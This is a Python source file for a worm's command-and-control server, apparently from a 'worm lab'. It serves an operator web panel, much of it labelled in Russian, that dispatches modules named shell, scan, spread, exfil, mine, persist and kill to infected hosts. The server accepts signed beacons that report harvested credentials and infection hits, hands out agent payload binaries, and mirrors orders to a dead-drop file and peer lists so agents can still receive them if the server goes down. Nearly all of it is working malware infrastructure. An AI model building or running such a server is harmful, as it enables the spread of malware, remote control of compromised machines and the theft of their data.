#!/usr/bin/env python3
"""Command server for the worm lab.

Signed JSON over HTTP. Operators queue modules, agents pick them up on the
next beacon. The same signed envelopes are mirrored to a dead-drop file and
served to peers, so an agent that lost the server can still get orders.

    python3 -m worm.c2 --secret <hex> --artifact .cache/worm/agent.bin
"""
import argparse
import base64
import hashlib
import hmac
import json
import os
import secrets
import sys
import threading
import time
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

from . import agent

INTERVAL = 30
HOST_TTL = 1800
PEER_TTL = 900
MAX_BODY = 256 * 1024
MAX_QUEUE = 32
HTML = """<!doctype html><html lang="ru"><head><meta charset="utf-8">
<title>worm c2</title><meta name="viewport" content="width=device-width,initial-scale=1">
<style>
:root{color-scheme:dark}body{background:#111;color:#ddd;font:13px ui-monospace,monospace;margin:20px}
h1{font-size:16px;font-weight:600;margin:0 0 10px}p.hint{color:#777;margin:0 0 18px}
table{border-collapse:collapse;width:100%;margin-bottom:18px}td,th{border-bottom:1px solid #262626;
padding:4px 8px;text-align:left;vertical-align:top}th{color:#888;font-weight:400}
tr.hit td{color:#a6ffa6}td.site{cursor:pointer}tr:hover{background:#1a1a1a}
form{display:flex;gap:8px;flex-wrap:wrap;align-items:flex-start;margin-bottom:20px}
select,input,textarea,button{background:#1b1b1b;color:#ddd;border:1px solid #333;
border-radius:4px;padding:5px 7px;font:inherit}textarea{width:340px;height:62px}
button{cursor:pointer}button:hover{border-color:#666}pre{white-space:pre-wrap;color:#9c9}
#log{color:#888;margin-left:8px}.muted{color:#666}
</style></head><body>
<h1>worm c2</h1>
<p class="hint">beacon: <span id="url"></span> · dead drop: <span id="dd"></span>
 · <a href="/txt" style="color:#89b">TXT</a></p>
<form id="f">
<select name="site" id="site"><option value="">все (broadcast)</option></select>
<select name="m"></select>
<input name="a" placeholder="аргумент: команда, подсеть, 1.2.3.4:23" size="38">
<button>отправить</button><span id="log"></span>
</form>
<table><thead><tr><th>site</th><th>кто</th><th>система</th><th>uid</th>
<th>связь</th><th>найдено</th><th>результаты</th></tr></thead><tbody id="hosts"></tbody></table>
<script>
const mods = ["shell","scan","spread","exfil","sleep","update","mine","ping","persist","kill"];
const sel = document.querySelector("[name=m]");
mods.forEach(m => sel.add(new Option(m, m)));
document.getElementById("url").textContent = location.origin;
let chosen = null;
async function tick(){
  const r = await fetch("/state.json"); const s = await r.json();
  document.getElementById("dd").textContent = s.dead_drop || "выключен";
  const box = document.getElementById("hosts"); box.textContent = "";
  const pick = document.getElementById("site");
  const keep = pick.value;
  while (pick.options.length > 1) pick.remove(1);
  for (const h of s.hosts) {
    pick.add(new Option(h.site, h.site));
    const tr = document.createElement("tr");
    if (h.hit) tr.className = "hit";
    const cells = [h.site, (h.info.user || "?") + "@" + (h.info.ip || "?"),
      (h.info.os || "?") + " / " + (h.info.py || "?"), String(h.info.uid ?? "?"),
      ago(h.last), h.hit || "—", (h.results||[]).map(x => x.m + ": " + x.r).join("\\n") || "—"];
    cells.forEach((v, i) => { const td = document.createElement("td");
      td.textContent = v; if (i === 0) { td.className = "site";
      td.onclick = () => { pick.value = h.site; }; } tr.append(td); });
    box.append(tr);
  }
  pick.value = keep;
}
function ago(t){ const s = Math.max(0, Date.now()/1000 - t);
  return s < 60 ? Math.round(s) + " с" : Math.round(s/60) + " мин"; }
document.getElementById("f").onsubmit = async (e) => {
  e.preventDefault();
  const data = Object.fromEntries(new FormData(e.target));
  data.a = data.a || "";
  const r = await fetch("/cmd", {method:"POST", body: JSON.stringify(data)});
  const j = await r.json();
  document.getElementById("log").textContent = j.ok ? " поставлено" : " " + j.error;
  setTimeout(() => document.getElementById("log").textContent = "", 3000);
};
tick(); setInterval(tick, 3000);
</script></body></html>"""


class State:
    def __init__(self, secret, artifact="", dead_drop="", ttl=HOST_TTL):
        self.secret = secret
        self.artifact = artifact
        self.dead_drop = dead_drop
        self.ttl = ttl
        self.lock = threading.RLock()
        self.hosts = {}
        self.queue = {}
        self.broadcast = []
        self.nonces = deque(maxlen=4096)
        self.nonce_set = set()

    def sign(self, body):
        blob = json.dumps(body, sort_keys=True, separators=(",", ":")).encode()
        return hmac.new(self.secret, blob, hashlib.sha256).hexdigest()

    def sealed(self, commands, peers=None, for_site=""):
        body = {
            "ts": int(time.time()),
            "nonce": secrets.token_hex(8),
            "interval": INTERVAL,
            "commands": commands[:16],
            "peers": [p for p in (peers or []) if p != for_site][:32],
        }
        return json.dumps({"sig": self.sign(body), "body": body}).encode()

    def seen(self, nonce):
        with self.lock:
            if not nonce or nonce in self.nonce_set:
                return False
            self.nonce_set.add(nonce)
            if len(self.nonce_set) > 4096 and self.nonces:
                self.nonce_set.discard(self.nonces[0])
            self.nonces.append(nonce)
            return True

    def live(self):
        now = time.time()
        with self.lock:
            return [row["site"] for row in self.hosts.values()
                    if now - row["last"] < PEER_TTL]

    def register(self, body):
        site = str(body.get("site") or "")[:64]
        if not site:
            raise ValueError("site")
        with self.lock:
            row = self.hosts.setdefault(site, {
                "site": site, "info": {}, "creds": [], "results": [], "hit": "",
                "first": time.time()})
            row["last"] = time.time()
            if body.get("info"):
                row["info"] = body["info"]
            else:
                row.setdefault("info", {})
            row["parent"] = str(body.get("parent") or "")
            row["version"] = str(body.get("v") or "")
            row["uptime"] = int(body.get("uptime") or 0)
            row["creds"] = (body.get("creds") or [])[:8]
            row["telemetry"] = body.get("stats") or {}
            for hit in body.get("found") or []:
                if hit.get("result") == "infected":
                    row["hit"] = "%s:%s" % (hit.get("site"), hit.get("user"))
            for result in body.get("results") or []:
                row["results"].append({"m": str(result.get("m"))[:24],
                                       "r": str(result.get("r"))[:4000],
                                       "ts": int(time.time())})
            row["results"] = row["results"][-20:]
            queued = self.drain(site)
        return site, queued

    def drain(self, site):
        now = time.time()
        with self.lock:
            own = [c for c in self.queue.get(site, []) if c["exp"] > now]
            self.queue[site] = []
            broad = [c for c in self.broadcast if c["exp"] > now]
            self.broadcast = broad
            return own + broad

    def command(self, site, module, arg):
        if module not in agent.MODULES:
            raise ValueError("unknown module")
        cmd = {"id": secrets.token_hex(4), "m": module, "a": str(arg)[:2000],
               "ts": int(time.time()), "exp": time.time() + 900}
        with self.lock:
            if site:
                self.queue.setdefault(site, []).append(cmd)
                if len(self.queue[site]) > MAX_QUEUE:
                    self.queue[site] = self.queue[site][-MAX_QUEUE:]
            else:
                self.broadcast.append(cmd)
                if len(self.broadcast) > MAX_QUEUE:
                    self.broadcast = self.broadcast[-MAX_QUEUE:]
        self.publish()
        return cmd

    def snapshot(self):
        now = time.time()
        with self.lock:
            rows = []
            for row in self.hosts.values():
                rows.append({k: row[k] for k in
                             ("site", "info", "last", "creds", "results", "hit")})
        rows.sort(key=lambda row: row["last"], reverse=True)
        return {"hosts": rows, "now": now, "dead_drop": self.dead_drop}

    def publish(self):
        if not self.dead_drop:
            return
        now = time.time()
        with self.lock:
            commands = [c for c in self.broadcast if c["exp"] > now]
        envelope = self.sealed(commands)
        path = self.dead_drop
        try:
            os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
            tmp = path + ".tmp"
            with open(tmp, "wb") as handle:
                handle.write(envelope)
            os.replace(tmp, path)
        except OSError:
            pass


def make_handler(state):
    class Handler(BaseHTTPRequestHandler):
        server_version = "worm-c2/1.0"

        def log_message(self, fmt, *args):
            sys.stdout.write("%s %s\n" % (time.strftime("%H:%M:%S"), fmt % args))

        def token(self, site):
            return hmac.new(state.secret, ("n:" + site).encode(),
                            hashlib.sha256).hexdigest()[:16]

        def trusted(self, query):
            site = (query.get("site") or [""])[0][:64]
            key = (query.get("key") or [""])[0]
            return site, hmac.compare_digest(self.token(site), key)

        def reply(self, code, body=b"", ctype="application/json"):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if body:
                self.wfile.write(body)

        def do_GET(self):
            path = urlparse(self.path).path
            while path.startswith("//"):
                path = path[1:]
            if path == "/":
                return self.reply(200, HTML.encode(), "text/html; charset=utf-8")
            if path == "/state.json":
                return self.reply(200, json.dumps(state.snapshot()).encode())
            if path == "/health":
                return self.reply(200, b'{"ok":true}')
            if path == "/n/key":
                site = (parse_qs(urlparse(self.path).query).get("site") or [""])[0][:64]
                return self.reply(200, self.token(site).encode(), "text/plain")
            if path == "/n/poll":
                query = parse_qs(urlparse(self.path).query)
                site, ok = self.trusted(query)
                if not ok:
                    return self.reply(403, b"key")
                info = {k: (query.get(k) or [""])[0][:64]
                        for k in ("host", "arch", "uid", "os")}
                try:
                    _, commands = state.register({"site": site, "v": "native",
                                                  "info": info})
                except ValueError as exc:
                    return self.reply(400, str(exc).encode())
                lines = "\n".join(
                    "%s\t%s\t%s" % (c["id"], c["m"],
                                     base64.b64encode(c["a"].encode()).decode())
                    for c in commands).encode()
                return self.reply(200, lines, "text/plain")
            if path == "/n/result":
                query = parse_qs(urlparse(self.path).query)
                site, ok = self.trusted(query)
                if not ok:
                    return self.reply(403, b"key")
                try:
                    value = base64.b64decode((query.get("r") or [""])[0][:6000])
                except ValueError:
                    return self.reply(400, b"b64")
                state.register({"site": site, "v": "native", "results": [
                    {"m": (query.get("m") or ["?"])[0],
                     "r": value.decode("utf-8", "replace")}]})
                return self.reply(200, b"ok", "text/plain")
            if path == "/pull":
                return self.reply(200, state.sealed(state.broadcast,
                                                    state.live()))
            if path == "/txt":
                return self.reply(200, base64.b64encode(
                    state.sealed(state.broadcast)).decode(), "text/plain")
            if path in ("/payload/latest", "/payload/latest.sig"):
                if not state.artifact or not os.path.isfile(state.artifact):
                    return self.reply(404, b'{"error":"no artifact"}')
                with open(state.artifact, "rb") as handle:
                    blob = handle.read()
                if path.endswith(".sig"):
                    digest = self.headers.get("X-Digest", "")
                    sig = hmac.new(state.secret, digest.encode(),
                                   hashlib.sha256).hexdigest()
                    return self.reply(200, sig.encode(), "text/plain")
                return self.reply(200, blob, "application/octet-stream")
            if path.startswith("/payload/"):
                tag = path.rsplit("/", 1)[-1]
                if not state.artifact or not os.path.isfile(state.artifact):
                    return self.reply(404, b'{"error":"no artifact"}')
                with open(state.artifact, "rb") as handle:
                    blob = handle.read()
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(blob)))
                self.send_header("X-Tag", tag)
                self.end_headers()
                self.wfile.write(blob)
                return
            return self.reply(404, b'{"error":"not found"}')

        def read_body(self):
            size = int(self.headers.get("Content-Length") or 0)
            if size > MAX_BODY:
                raise ValueError("body too large")
            return self.rfile.read(size)

        def do_POST(self):
            path = urlparse(self.path).path
            try:
                raw = self.read_body()
            except ValueError as exc:
                return self.reply(413, json.dumps({"error": str(exc)}).encode())
            if path == "/beacon":
                got = self.headers.get("X-Sig", "")
                want = hmac.new(state.secret, raw, hashlib.sha256).hexdigest()
                if not hmac.compare_digest(got, want):
                    return self.reply(403, b'{"error":"bad signature"}')
                try:
                    body = json.loads(raw)
                    if not state.seen(str(body.get("nonce") or "")):
                        return self.reply(409, b'{"error":"replay"}')
                    site, commands = state.register(body)
                except (ValueError, TypeError) as exc:
                    return self.reply(400, json.dumps({"error": str(exc)}).encode())
                return self.reply(200, state.sealed(commands, state.live(), site))
            if path == "/cmd":
                ctype = self.headers.get("Content-Type", "")
                try:
                    if "json" in ctype:
                        form = json.loads(raw)
                    else:
                        form = {k: v[0] for k, v in
                                parse_qs(raw.decode()).items()}
                    cmd = state.command(str(form.get("site") or ""),
                                        str(form.get("m") or ""),
                                        form.get("a") or "")
                except (ValueError, TypeError, json.JSONDecodeError) as exc:
                    return self.reply(400, json.dumps({"error": str(exc)}).encode())
                return self.reply(200, json.dumps({"ok": True, "id": cmd["id"]}).encode())
            return self.reply(404, b'{"error":"not found"}')

    return Handler


def serve(secret, port, artifact="", dead_drop="", host="127.0.0.1"):
    state = State(secret, artifact, dead_drop)
    server = ThreadingHTTPServer((host, port), make_handler(state))
    server.daemon_threads = True
    stop = threading.Event()

    def publisher():
        while not stop.wait(30):
            state.publish()

    threading.Thread(target=publisher, daemon=True).start()
    state.publish()
    print(f"c2 on http://{host}:{server.server_address[1]} secret={secret.hex()}")
    if dead_drop:
        print(f"dead drop: file://{os.path.abspath(dead_drop)}")
    return state, server


def main(argv=None):
    parser = argparse.ArgumentParser(description="worm command server")
    parser.add_argument("--port", type=int, default=8901)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--secret", help="hex, must match agents")
    parser.add_argument("--artifact", default="", help="current agent artifact")
    parser.add_argument("--dead-drop", default="", help="file mirror of commands")
    args = parser.parse_args(argv)
    secret = bytes.fromhex(args.secret) if args.secret else secrets.token_bytes(16)
    _, server = serve(secret, args.port, args.artifact, args.dead_drop, args.host)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        server.shutdown()


if __name__ == "__main__":
    main()
